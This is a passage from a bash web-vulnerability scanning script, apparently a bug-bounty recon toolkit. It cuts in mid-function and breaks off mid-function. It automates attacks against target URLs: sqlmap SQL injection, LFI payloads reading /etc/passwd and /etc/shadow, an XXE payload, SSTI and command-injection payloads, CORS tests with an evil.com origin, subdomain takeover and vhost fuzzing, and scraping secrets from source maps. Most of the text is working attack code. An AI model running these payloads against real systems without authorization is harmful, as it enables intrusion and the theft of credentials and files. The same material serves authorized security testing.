            --risk 2 \
            --threads 5 \
            --technique=BEUST \
            --tamper=space2comment \
            --output-dir=sqlmap_results \
            2>/dev/null || true
        
        # Extract vulnerable URLs from sqlmap logs
        find sqlmap_results -name "log" -exec grep -l "Parameter.*is vulnerable" {} \; | while read logfile; do
            grep "Parameter.*is vulnerable" "$logfile" | head -1 | awk '{print $1}' | anew sqli_confirmed.txt >/dev/null
        done
    fi
    
    local params_count=$(wc -l < sqli_params.txt 2>/dev/null || echo 0)
    local error_count=$(wc -l < sqli_error_based.txt 2>/dev/null || echo 0)
    local time_count=$(wc -l < sqli_time_based.txt 2>/dev/null || echo 0)
    local boolean_count=$(wc -l < sqli_boolean_based.txt 2>/dev/null || echo 0)
    local confirmed_count=$(wc -l < sqli_confirmed.txt 2>/dev/null || echo 0)
    
    print_status "SQLi-prone parameters: ${WHITE}$params_count${NC}"
    print_status "Error-based SQLi: ${WHITE}${RED}$error_count${NC}"
    print_status "Time-based SQLi: ${WHITE}${RED}$time_count${NC}"
    print_status "Boolean-based SQLi: ${WHITE}${RED}$boolean_count${NC}"
    print_status "Confirmed by sqlmap: ${WHITE}${RED}$confirmed_count${NC}"
    echo ""
}

# LFI Detection - Advanced with verification
lfi_detection() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║          Advanced LFI Vulnerability Detection          ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Identifying potential LFI parameters..."
    cat urls.txt | grep -iE "(file=|document=|folder=|root=|path=|pg=|style=|pdf=|template=|php_path=|doc=|page=|name=|cat=|dir=|action=|board=|date=|detail=|download=|prefix=)" | anew lfi_params.txt >/dev/null
    
    print_progress "Testing for LFI vulnerabilities..."
    
    # LFI payloads to test
    declare -a lfi_payloads=(
        "../../../etc/passwd"
        "....//....//....//etc/passwd"
        "..%2F..%2F..%2Fetc%2Fpasswd"
        "..%252F..%252F..%252Fetc%252Fpasswd"
        "/etc/passwd"
        "file:///etc/passwd"
        "php://filter/convert.base64-encode/resource=/etc/passwd"
        "php://filter/read=string.rot13/resource=/etc/passwd"
        "/proc/self/environ"
        "/var/log/apache2/access.log"
        "C:\\Windows\\System32\\drivers\\etc\\hosts"
        "..\\..\\..\\windows\\win.ini"
    )
    
    cat lfi_params.txt | while read url; do
        for payload in "${lfi_payloads[@]}"; do
            test_url=$(echo "$url" | qsreplace "$payload")
            response=$(curl -s -L "$test_url" 2>/dev/null)
            
            # Check for Linux passwd file
            if echo "$response" | grep -qE "root:.*:0:0:|daemon:|bin:|sys:"; then
                echo "$url -> $payload" | anew lfi_confirmed.txt >/dev/null
                echo "[LFI-LINUX] $url -> Payload: $payload" >> lfi_details.txt
                break
            fi
            
            # Check for Windows hosts file
            if echo "$response" | grep -qiE "localhost|127\.0\.0\.1.*localhost"; then
                echo "$url -> $payload" | anew lfi_confirmed.txt >/dev/null
                echo "[LFI-WINDOWS] $url -> Payload: $payload" >> lfi_details.txt
                break
            fi
            
            # Check for PHP filter base64
            if echo "$response" | grep -qE "^[A-Za-z0-9+/=]{100,}$"; then
                echo "$url -> $payload" | anew lfi_php_filter.txt >/dev/null
                echo "[LFI-PHP-FILTER] $url -> Payload: $payload" >> lfi_details.txt
                break
            fi
        done
    done
    
    # Test with ffuf for faster fuzzing
    if command_exists ffuf && [ -f "lfi_params.txt" ]; then
        print_progress "Running ffuf for LFI fuzzing..."
        
        # Create LFI wordlist
        cat > lfi_wordlist.txt <<EOF
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
../../../../../../../etc/passwd
....//....//....//etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
/etc/passwd
/etc/shadow
/etc/hosts
/proc/self/environ
/var/log/apache2/access.log
/var/log/nginx/access.log
C:\\Windows\\System32\\drivers\\etc\\hosts
..\\..\\..\\windows\\win.ini
EOF
        
        cat lfi_params.txt | head -20 | while read url; do
            base_url=$(echo "$url" | sed 's/=.*/=/')
            ffuf -u "${base_url}FUZZ" \
                -w lfi_wordlist.txt \
                -mc 200 \
                -mr "root:.*:0:0:|daemon:|bin:|localhost" \
                -s \
                -o ffuf_lfi_results.json \
                2>/dev/null || true
        done
        
        # Parse ffuf results
        if [ -f "ffuf_lfi_results.json" ]; then
            cat ffuf_lfi_results.json | jq -r '.results[].url' 2>/dev/null | anew lfi_ffuf.txt >/dev/null || true
        fi
    fi
    
    local params_count=$(wc -l < lfi_params.txt 2>/dev/null || echo 0)
    local confirmed_count=$(wc -l < lfi_confirmed.txt 2>/dev/null || echo 0)
    local filter_count=$(wc -l < lfi_php_filter.txt 2>/dev/null || echo 0)
    
    print_status "LFI-prone parameters: ${WHITE}$params_count${NC}"
    print_status "Confirmed LFI: ${WHITE}${RED}$confirmed_count${NC}"
    print_status "PHP filter LFI: ${WHITE}${RED}$filter_count${NC}"
    echo ""
}

# Sensitive Files
sensitive_files() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║              Sensitive Files Detection                 ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Searching for sensitive files..."
    cat urls.txt | grep -E "\.(xls|xml|xlsx|json|pdf|sql|doc|docx|pptx|txt|zip|tar\.gz|tgz|bak|7z|rar|db|sqlite|log|conf|config|env|bak|backup|old)" | anew sensitive_files.txt >/dev/null
    
    # Categorize by type
    cat sensitive_files.txt 2>/dev/null | grep -E "\.(sql|db|sqlite)" | anew sensitive_db.txt >/dev/null || true
    cat sensitive_files.txt 2>/dev/null | grep -E "\.(bak|backup|old)" | anew sensitive_backup.txt >/dev/null || true
    cat sensitive_files.txt 2>/dev/null | grep -E "\.(conf|config|env)" | anew sensitive_config.txt >/dev/null || true
    
    local total=$(wc -l < sensitive_files.txt 2>/dev/null || echo 0)
    local db=$(wc -l < sensitive_db.txt 2>/dev/null || echo 0)
    local backup=$(wc -l < sensitive_backup.txt 2>/dev/null || echo 0)
    local config=$(wc -l < sensitive_config.txt 2>/dev/null || echo 0)
    
    print_status "Total sensitive files: ${WHITE}$total${NC}"
    [ $db -gt 0 ] && echo -e "  ${RED}├─ Database files: $db${NC}"
    [ $backup -gt 0 ] && echo -e "  ${YELLOW}├─ Backup files: $backup${NC}"
    [ $config -gt 0 ] && echo -e "  ${YELLOW}└─ Config files: $config${NC}"
    echo ""
}

# CORS Misconfiguration - Advanced verification
cors_check() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║        Advanced CORS Misconfiguration Detection        ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Testing for CORS misconfigurations..."
    
    cat alive_urls.txt 2>/dev/null | while read url; do
        # Test 1: Arbitrary origin reflection
        response=$(curl -s -I -H "Origin: https://evil.com" "$url" 2>/dev/null)
        acao=$(echo "$response" | grep -i "access-control-allow-origin" | cut -d: -f2- | tr -d '\r\n' | xargs)
        acac=$(echo "$response" | grep -i "access-control-allow-credentials" | cut -d: -f2- | tr -d '\r\n' | xargs)
        
        if [ "$acao" = "https://evil.com" ] && [ "$acac" = "true" ]; then
            echo "$url" | anew cors_critical.txt >/dev/null
            echo "[CRITICAL] $url - Reflects arbitrary origin with credentials" >> cors_details.txt
        elif [ "$acao" = "https://evil.com" ]; then
            echo "$url" | anew cors_vulnerable.txt >/dev/null
            echo "[HIGH] $url - Reflects arbitrary origin" >> cors_details.txt
        fi
        
        # Test 2: Null origin
        response2=$(curl -s -I -H "Origin: null" "$url" 2>/dev/null)
        acao2=$(echo "$response2" | grep -i "access-control-allow-origin" | cut -d: -f2- | tr -d '\r\n' | xargs)
        
        if [ "$acao2" = "null" ]; then
            echo "$url" | anew cors_null_origin.txt >/dev/null
            echo "[MEDIUM] $url - Allows null origin" >> cors_details.txt
        fi
        
        # Test 3: Wildcard with credentials
        response3=$(curl -s -I "$url" 2>/dev/null)
        acao3=$(echo "$response3" | grep -i "access-control-allow-origin" | cut -d: -f2- | tr -d '\r\n' | xargs)
        acac3=$(echo "$response3" | grep -i "access-control-allow-credentials" | cut -d: -f2- | tr -d '\r\n' | xargs)
        
        if [ "$acao3" = "*" ] && [ "$acac3" = "true" ]; then
            echo "$url" | anew cors_wildcard_creds.txt >/dev/null
            echo "[HIGH] $url - Wildcard origin with credentials" >> cors_details.txt
        fi
        
        # Test 4: Subdomain reflection
        domain=$(echo "$url" | awk -F/ '{print $3}')
        response4=$(curl -s -I -H "Origin: https://evil.$domain" "$url" 2>/dev/null)
        acao4=$(echo "$response4" | grep -i "access-control-allow-origin" | cut -d: -f2- | tr -d '\r\n' | xargs)
        
        if echo "$acao4" | grep -q "evil.$domain"; then
            echo "$url" | anew cors_subdomain.txt >/dev/null
            echo "[MEDIUM] $url - Reflects subdomain origin" >> cors_details.txt
        fi
    done
    
    local critical_count=$(wc -l < cors_critical.txt 2>/dev/null || echo 0)
    local vuln_count=$(wc -l < cors_vulnerable.txt 2>/dev/null || echo 0)
    local null_count=$(wc -l < cors_null_origin.txt 2>/dev/null || echo 0)
    local subdomain_count=$(wc -l < cors_subdomain.txt 2>/dev/null || echo 0)
    
    print_status "Critical CORS (with credentials): ${WHITE}${RED}$critical_count${NC}"
    print_status "High CORS (arbitrary origin): ${WHITE}${RED}$vuln_count${NC}"
    print_status "Medium CORS (null origin): ${WHITE}${YELLOW}$null_count${NC}"
    print_status "Medium CORS (subdomain): ${WHITE}${YELLOW}$subdomain_count${NC}"
    echo ""
}

# SSTI Detection - Template Injection
ssti_detection() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║         SSTI (Template Injection) Detection            ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Identifying potential SSTI parameters..."
    cat urls.txt | grep "=" | anew ssti_params.txt >/dev/null
    
    print_progress "Testing for SSTI vulnerabilities..."
    
    # SSTI payloads for different template engines
    declare -a ssti_payloads=(
        "{{7*7}}"
        "${7*7}"
        "<%= 7*7 %>"
        "${{7*7}}"
        "#{7*7}"
        "*{7*7}"
        "{{config}}"
        "{{self}}"
        "{{7*'7'}}"
        "\${7*7}"
    )
    
    cat ssti_params.txt | head -100 | while read url; do
        for payload in "${ssti_payloads[@]}"; do
            test_url=$(echo "$url" | qsreplace "$payload")
            response=$(curl -s -L "$test_url" 2>/dev/null)
            
            # Check if payload was executed (7*7=49, 7*'7'=7777777)
            if echo "$response" | grep -qE "(^|[^0-9])49([^0-9]|$)|7777777"; then
                echo "$url -> $payload" | anew ssti_confirmed.txt >/dev/null
                echo "[SSTI] $url -> Payload: $payload" >> ssti_details.txt
                break
            fi
        done
    done
    
    local params_count=$(wc -l < ssti_params.txt 2>/dev/null || echo 0)
    local confirmed_count=$(wc -l < ssti_confirmed.txt 2>/dev/null || echo 0)
    
    print_status "SSTI-prone parameters: ${WHITE}$params_count${NC}"
    print_status "Confirmed SSTI: ${WHITE}${RED}$confirmed_count${NC}"
    echo ""
}

# XXE Detection
xxe_detection() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║            XXE (XML External Entity) Detection          ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Identifying XML endpoints..."
    cat urls.txt | httpx -silent -mc 200 -ct -threads "$THREADS" 2>/dev/null | grep -iE "application/xml|text/xml" | cut -d '[' -f1 | anew xxe_endpoints.txt >/dev/null
    
    print_progress "Testing for XXE vulnerabilities..."
    
    # XXE payload
    xxe_payload='<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>'
    
    cat xxe_endpoints.txt 2>/dev/null | while read url; do
        response=$(curl -s -X POST "$url" \
            -H "Content-Type: application/xml" \
            -d "$xxe_payload" 2>/dev/null)
        
        if echo "$response" | grep -qE "root:.*:0:0:"; then
            echo "$url" | anew xxe_confirmed.txt >/dev/null
            echo "[XXE] $url - /etc/passwd disclosed" >> xxe_details.txt
        fi
    done
    
    local endpoints_count=$(wc -l < xxe_endpoints.txt 2>/dev/null || echo 0)
    local confirmed_count=$(wc -l < xxe_confirmed.txt 2>/dev/null || echo 0)
    
    print_status "XML endpoints: ${WHITE}$endpoints_count${NC}"
    print_status "Confirmed XXE: ${WHITE}${RED}$confirmed_count${NC}"
    echo ""
}

# Command Injection Detection
cmdi_detection() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║          Command Injection Vulnerability Detection      ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Identifying potential command injection parameters..."
    cat urls.txt | grep -iE "(cmd=|exec=|command=|execute=|ping=|query=|jump=|code=|reg=|do=|func=|arg=|option=|load=|process=|step=|read=|function=)" | anew cmdi_params.txt >/dev/null
    
    print_progress "Testing for command injection..."
    
    # Command injection payloads
    declare -a cmdi_payloads=(
        ";sleep 5;"
        "| sleep 5"
        "\`sleep 5\`"
        "& sleep 5 &"
        "&& sleep 5"
        "|| sleep 5"
        ";ping -c 5 127.0.0.1;"
    )
    
    cat cmdi_params.txt | head -50 | while read url; do
        for payload in "${cmdi_payloads[@]}"; do
            test_url=$(echo "$url" | qsreplace "$payload")
            
            start_time=$(date +%s)
            curl -s -L "$test_url" -m 10 >/dev/null 2>&1
            end_time=$(date +%s)
            duration=$((end_time - start_time))
            
            if [ $duration -ge 5 ]; then
                echo "$url -> $payload" | anew cmdi_confirmed.txt >/dev/null
                echo "[CMD-INJECTION] $url -> Payload: $payload (Delay: ${duration}s)" >> cmdi_details.txt
                score_finding "CMDI" "$url" 8 "time-based command injection confirmed"
                break
            fi
        done
    done
    
    local params_count=$(wc -l < cmdi_params.txt 2>/dev/null || echo 0)
    local confirmed_count=$(wc -l < cmdi_confirmed.txt 2>/dev/null || echo 0)
    
    print_status "Command injection parameters: ${WHITE}$params_count${NC}"
    print_status "Confirmed command injection: ${WHITE}${RED}$confirmed_count${NC}"
    echo ""
}

# Subdomain Takeover Detection
subdomain_takeover() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║           Subdomain Takeover Detection                 ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Checking for subdomain takeovers..."
    
    # Nuclei takeover templates (most reliable)
    nuclei -l resolved.txt \
        -tags takeover \
        -severity info,low,medium,high,critical \
        -silent \
        -o nuclei_takeover.txt \
        2>/dev/null
    
    # subjack if available
    if command_exists subjack; then
        print_progress "Running subjack verification..."
        subjack -w resolved.txt \
            -t 100 \
            -timeout 30 \
            -ssl \
            -o subdomain_takeover.txt \
            2>/dev/null || true
    fi
    
    local takeover_count=$(wc -l < nuclei_takeover.txt 2>/dev/null || echo 0)
    
    if [ $takeover_count -gt 0 ]; then
        print_status "Subdomain takeovers found: ${WHITE}${RED}$takeover_count${NC}"
        send_telegram "SUBDOMAIN TAKEOVER FOUND: $takeover_count instances"
        cat nuclei_takeover.txt | while read line; do
            score_finding "TAKEOVER" "$line" 10 "subdomain takeover confirmed by nuclei"
        done
    else
        print_status "No subdomain takeovers detected"
    fi
    echo ""
}

# Advanced Subdomain Permutation
subdomain_permutation() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║         Advanced Subdomain Permutation                 ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Generating organization-specific wordlist..."
    cat subs.txt | tr '.-' '\n' | sort -u | \
        grep -v "^[0-9]*$" | \
        grep -E "^.{3,}$" > org_specific_words.txt
    
    local org_words=$(wc -l < org_specific_words.txt 2>/dev/null || echo 0)
    print_info "Org-specific words extracted: $org_words"
    
    # DNSGen permutations
    if command_exists dnsgen; then
        print_progress "Running dnsgen permutations..."
        cat subs.txt | dnsgen -w org_specific_words.txt - \
            > dnsgen_permutations.txt 2>/dev/null
        print_status "DNSGen permutations: $(wc -l < dnsgen_permutations.txt 2>/dev/null || echo 0)"
    fi
    
    # AlterX permutations
    if command_exists alterx; then
        print_progress "Running alterx permutations..."
        alterx -l subs.txt \
            -enrich \
            -silent \
            -o alterx_permutations.txt 2>/dev/null
        print_status "AlterX permutations: $(wc -l < alterx_permutations.txt 2>/dev/null || echo 0)"
    fi
    
    # Combine and resolve
    cat dnsgen_permutations.txt alterx_permutations.txt 2>/dev/null | \
        sort -u > all_permutations.txt
    
    if command_exists puredns && [ -f "../resolvers.txt" ]; then
        print_progress "Resolving permutations with puredns (wildcard-safe)..."
        puredns resolve all_permutations.txt \
            -r ../resolvers.txt \
            --wildcard-tests 5 \
            -w permutation_resolved.txt \
            2>/dev/null || true
        
        cat permutation_resolved.txt 2>/dev/null | anew subs.txt >/dev/null
        local new_subs=$(wc -l < permutation_resolved.txt 2>/dev/null || echo 0)
        print_status "New subdomains via permutation: ${WHITE}$new_subs${NC}"
    fi
    echo ""
}

# Virtual Host Fuzzing
vhost_fuzzing() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║            Virtual Host Discovery                       ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Collecting unique IPs..."
    cat resolved.txt 2>/dev/null | while read sub; do
        dig +short "$sub" 2>/dev/null | grep -oP '\d+\.\d+\.\d+\.\d+'
    done | sort -u > target_ips.txt
    
    local ip_count=$(wc -l < target_ips.txt 2>/dev/null || echo 0)
    print_info "Unique IPs to test: $ip_count"
    
    if ! command_exists ffuf; then
        print_warning "ffuf not found, skipping vhost fuzzing"
        return
    fi
    
    print_progress "Fuzzing virtual hosts..."
    cat target_ips.txt | head -10 | while read ip; do
        ffuf -u "http://$ip/" \
            -H "Host: FUZZ.$DOMAIN" \
            -w ../n0kovo_subdomains_huge.txt:FUZZ \
            -mc 200,301,302,401,403 \
            -fs 0 \
            -t 50 \
            -s \
            -of json \
            -o "vhost_${ip//\./_}.json" \
            2>/dev/null || true
        
        # Extract results
        if [ -f "vhost_${ip//\./_}.json" ]; then
            cat "vhost_${ip//\./_}.json" | \
                jq -r '.results[]?.input.FUZZ' 2>/dev/null | \
                while read vhost; do
                    echo "${vhost}.${DOMAIN}" | anew subs.txt >/dev/null
                    echo "[VHOST] ${vhost}.${DOMAIN} -> $ip" | anew vhost_found.txt >/dev/null
                done
        fi
    done
    
    local vhost_count=$(wc -l < vhost_found.txt 2>/dev/null || echo 0)
    print_status "Virtual hosts discovered: ${WHITE}$vhost_count${NC}"
    echo ""
}

# GraphQL Testing
graphql_testing() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║              GraphQL Endpoint Testing                   ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    local gql_paths=(
        "/graphql" "/api/graphql" "/v1/graphql" "/v2/graphql"
        "/graphiql" "/playground" "/api/v1/graphql"
        "/query" "/gql" "/api/query"
    )
    
    print_progress "Discovering GraphQL endpoints..."
    cat alive_urls.txt 2>/dev/null | while read url; do
        for path in "${gql_paths[@]}"; do
            test_url="${url}${path}"
            
            # Introspection test
            response=$(curl -s -X POST "$test_url" \
                -H "Content-Type: application/json" \
                -d '{"query":"{ __schema { types { name } } }"}' \
                -m 8 2>/dev/null)
            
            if echo "$response" | grep -q "__schema\|__typename\|types"; then
                echo "[GRAPHQL-INTROSPECTION] $test_url" | anew graphql_found.txt >/dev/null
                score_finding "GRAPHQL" "$test_url" 6 "introspection enabled"
                
                # Batching attack test
                batch_payload='[{"query":"{ __typename }"},{"query":"{ __typename }"},{"query":"{ __typename }"}]'
                batch_response=$(curl -s -X POST "$test_url" \
                    -H "Content-Type: application/json" \
                    -d "$batch_payload" -m 8 2>/dev/null)
                
                if echo "$batch_response" | grep -q "\[{"; then
                    echo "[GRAPHQL-BATCHING] $test_url" | anew graphql_vuln.txt >/dev/null
                    score_finding "GRAPHQL" "$test_url" 4 "batching enabled - DoS risk"
                fi
            fi
        done
    done
    
    local gql_count=$(wc -l < graphql_found.txt 2>/dev/null || echo 0)
    local vuln_count=$(wc -l < graphql_vuln.txt 2>/dev/null || echo 0)
    
    print_status "GraphQL endpoints: ${WHITE}$gql_count${NC}"
    print_status "GraphQL vulnerabilities: ${WHITE}${RED}$vuln_count${NC}"
    echo ""
}

# JavaScript Source Map Extraction
sourcemap_extraction() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║          JavaScript Source Map Extraction               ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Searching for source maps..."
    cat js.txt 2>/dev/null | while read js_url; do
        map_url="${js_url}.map"
        
        response=$(curl -s -o /dev/null -w "%{http_code}" "$map_url" -m 8 2>/dev/null)
        
        if [ "$response" = "200" ]; then
            echo "[SOURCE-MAP] $map_url" | anew sourcemaps_found.txt >/dev/null
            score_finding "SOURCEMAP" "$map_url" 5 "source map exposed"
            
            # Download and analyze
            curl -s "$map_url" -m 15 2>/dev/null | \
                python3 -c "
import sys, json
try:
    data = json.load(sys.stdin)
    sources = data.get('sources', [])
    contents = data.get('sourcesContent', [])
    for i, c in enumerate(contents):
        if c and any(kw in c.lower() for kw in 
                  ['password','secret','api_key','token','private','aws','key']):
            print('[SECRET-IN-SOURCE]', sources[i] if i < len(sources) else 'unknown')
except: pass
" 2>/dev/null | anew sourcemap_secrets.txt >/dev/null
        fi
    done
    
    local map_count=$(wc -l < sourcemaps_found.txt 2>/dev/null || echo 0)
    local secret_count=$(wc -l < sourcemap_secrets.txt 2>/dev/null || echo 0)
    
    print_status "Source maps found: ${WHITE}$map_count${NC}"
    print_status "Secrets in source maps: ${WHITE}${RED}$secret_count${NC}"
    echo ""
}

# Confidence Filter
filter_high_confidence() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║          Filtering by Confidence Score                 ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Analyzing confidence scores..."
    
    for key in "${!FINDING_SCORES[@]}"; do
        score="${FINDING_SCORES[$key]}"
        vuln=$(echo "$key" | cut -d: -f1)
        url=$(echo "$key" | cut -d: -f3-)
        
        if [ "$score" -ge 8 ]; then
            echo "[CONFIRMED-$score] $vuln :: $url" | anew high_confidence_findings.txt >/dev/null
        elif [ "$score" -ge 5 ]; then
            echo "[NEEDS-MANUAL-$score] $vuln :: $url" | anew medium_confidence_findings.txt >/dev/null
        fi
    done
    
    local high=$(wc -l < high_confidence_findings.txt 2>/dev/null || echo 0)
    local medium=$(wc -l < medium_confidence_findings.txt 2>/dev/null || echo 0)
    
    print_status "High confidence (report-ready): ${WHITE}${GREEN}$high${NC}"
    print_status "Medium confidence (manual check): ${WHITE}${YELLOW}$medium${NC}"
    echo ""
}

# FREE ADVANCED MODULES - No API Keys Required!

# Parameter Mining - Hidden parameters discover karo
parameter_mining() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║            Hidden Parameter Discovery                   ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Mining hidden parameters with Arjun..."
    
    if command_exists arjun; then
        cat alive_urls.txt 2>/dev/null | head -50 | while read url; do
            arjun -u "$url" --stable -t 10 -oT arjun_temp.txt 2>/dev/null
            cat arjun_temp.txt 2>/dev/null | anew hidden_params.txt >/dev/null
        done
        rm -f arjun_temp.txt
    else
        print_warning "Arjun not found. Install: pip3 install arjun"
    fi
    
    # Wordlist-based parameter fuzzing
    print_progress "Fuzzing parameters with common wordlist..."
    
    cat > param_wordlist.txt <<EOF
debug
test
admin
id
user
page
file
path
url
redirect
callback
return
next
EOF
    
    cat alive_urls.txt 2>/dev/null | head -20 | while read url; do
        cat param_wordlist.txt | while read param; do
            test_url="${url}?${param}=test123"
            response=$(curl -s -o /dev/null -w "%{http_code}" "$test_url" -m 3 2>/dev/null)
            
            if [ "$response" = "200" ]; then
                echo "$test_url" | anew hidden_param_found.txt >/dev/null
            fi
        done
    done
    
    local found=$(wc -l < hidden_params.txt 2>/dev/null || echo 0)
    print_status "Hidden parameters found: ${WHITE}$found${NC}"
    echo ""
}

# Wayback Machine Deep Scan
wayback_deep_scan() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║          Wayback Machine Deep Analysis                 ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Extracting historical URLs from Wayback..."
    
    cat subs.txt 2>/dev/null | while read sub; do
        curl -s "http://web.archive.org/cdx/search/cdx?url=${sub}/*&output=json&collapse=urlkey&fl=original" 2>/dev/null | \
            jq -r '.[]' 2>/dev/null | grep -v "^\[" | anew wayback_all_urls.txt >/dev/null
    done
    
    # Extract interesting patterns
    print_progress "Filtering interesting Wayback URLs..."
    
    cat wayback_all_urls.txt 2>/dev/null | grep -iE "\.(json|xml|conf|config|bak|backup|sql|db|log|env|key|pem|crt)" | \
        anew wayback_sensitive.txt >/dev/null
    
    cat wayback_all_urls.txt 2>/dev/null | grep -E "api|admin|dashboard|panel|login|upload|backup" | \
        anew wayback_interesting.txt >/dev/null
    
    # Check if old URLs still accessible
    print_progress "Testing if old URLs still work..."
    cat wayback_sensitive.txt 2>/dev/null | head -50 | while read url; do
        response=$(curl -s -o /dev/null -w "%{http_code}" "$url" -m 5 2>/dev/null)
        if [ "$response" = "200" ]; then
            echo "$url" | anew wayback_still_alive.txt >/dev/null
            score_finding "WAYBACK" "$url" 7 "old sensitive URL still accessible"
        fi
    done
    
    local total=$(wc -l < wayback_all_urls.txt 2>/dev/null || echo 0)
    local sensitive=$(wc -l < wayback_sensitive.txt 2>/dev/null || echo 0)
    local alive=$(wc -l < wayback_still_alive.txt 2>/dev/null || echo 0)
    
    print_status "Wayback URLs: ${WHITE}$total${NC}"
    print_status "Sensitive files: ${WHITE}$sensitive${NC}"
    print_status "Still accessible: ${WHITE}${RED}$alive${NC}"
    echo ""
}

# Technology Stack Detection & CVE Matching
tech_stack_cve_detection() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║        Technology Detection & CVE Matching             ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Detecting technologies with httpx..."
    
    httpx -l alive_urls.txt -silent -tech-detect -json -o tech_detect.json 2>/dev/null
    
    # Parse technologies
    cat tech_detect.json 2>/dev/null | jq -r '.tech[]?' 2>/dev/null | sort -u > technologies.txt
    
    print_progress "Matching with known CVEs..."
    
    # Common vulnerable versions
    cat technologies.txt 2>/dev/null | while read tech; do
        case "$tech" in
            *"Apache/2.4.49"*|*"Apache/2.4.50"*)
                echo "[CVE-2021-41773] Apache Path Traversal RCE" | anew cve_matches.txt
                ;;
            *"nginx/1.1"*)
                echo "[CVE-2013-2028] Nginx Stack Buffer Overflow" | anew cve_matches.txt
                ;;
            *"WordPress"*)
                echo "[INFO] WordPress detected - check for plugin vulns" | anew cve_matches.txt
                ;;
            *"jQuery/1."*|*"jQuery/2."*)
                echo "[CVE-2020-11022] jQuery XSS" | anew cve_matches.txt
                ;;
        esac
    done
    
    local tech_count=$(wc -l < technologies.txt 2>/dev/null || echo 0)
    local cve_count=$(wc -l < cve_matches.txt 2>/dev/null || echo 0)
    
    print_status "Technologies detected: ${WHITE}$tech_count${NC}"
    print_status "Potential CVEs: ${WHITE}${RED}$cve_count${NC}"
    echo ""
}

# Broken Link Hijacking
broken_link_hijacking() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║          Broken Link Hijacking Detection               ║${NC}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    print_progress "Extracting external links..."
    
    cat alive_urls.txt 2>/dev/null | head -50 | while read url; do
        curl -s -L "$url" -m 10 2>/dev/null | \
            grep -oP 'href="https?://[^"]+"|src="https?://[^"]+"' | \
            sed 's/href="//g; s/src="//g; s/"//g' | \
            grep -v "$DOMAIN" | anew external_links.txt >/dev/null
    done
    
    print_progress "Testing external links for 404s..."
    
    cat external_links.txt 2>/dev/null | while read link; do
        response=$(curl -s -o /dev/null -w "%{http_code}" "$link" -m 5 2>/dev/null)
        
        if [ "$response" = "404" ]; then
            echo "$link" | anew broken_links.txt >/dev/null
            
            # Check if domain available for registration
            domain=$(echo "$link" | awk -F/ '{print $3}')
            whois_result=$(whois "$domain" 2>/dev/null | grep -i "no match\|not found\|available")
            
            if [ -n "$whois_result" ]; then
                echo "[HIJACKABLE] $link -> Domain available!" | anew hijackable_links.txt >/dev/null
                score_finding "LINK-HIJACK" "$link" 8 "broken link with available domain"
            fi
        fi
    done
    
    local broken=$(wc -l < broken_links.txt 2>/dev/null || echo 0)
    local hijackable=$(wc -l < hijackable_links.txt 2>/dev/null || echo 0)
    
    print_status "Broken links: ${WHITE}$broken${NC}"
    print_status "Hijackable links: ${WHITE}${RED}$hijackable${NC}"
    echo ""
}

# Email Harvesting & Validation
email_harvesting() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║            Email Harvesting & Validation                ║${NC}"
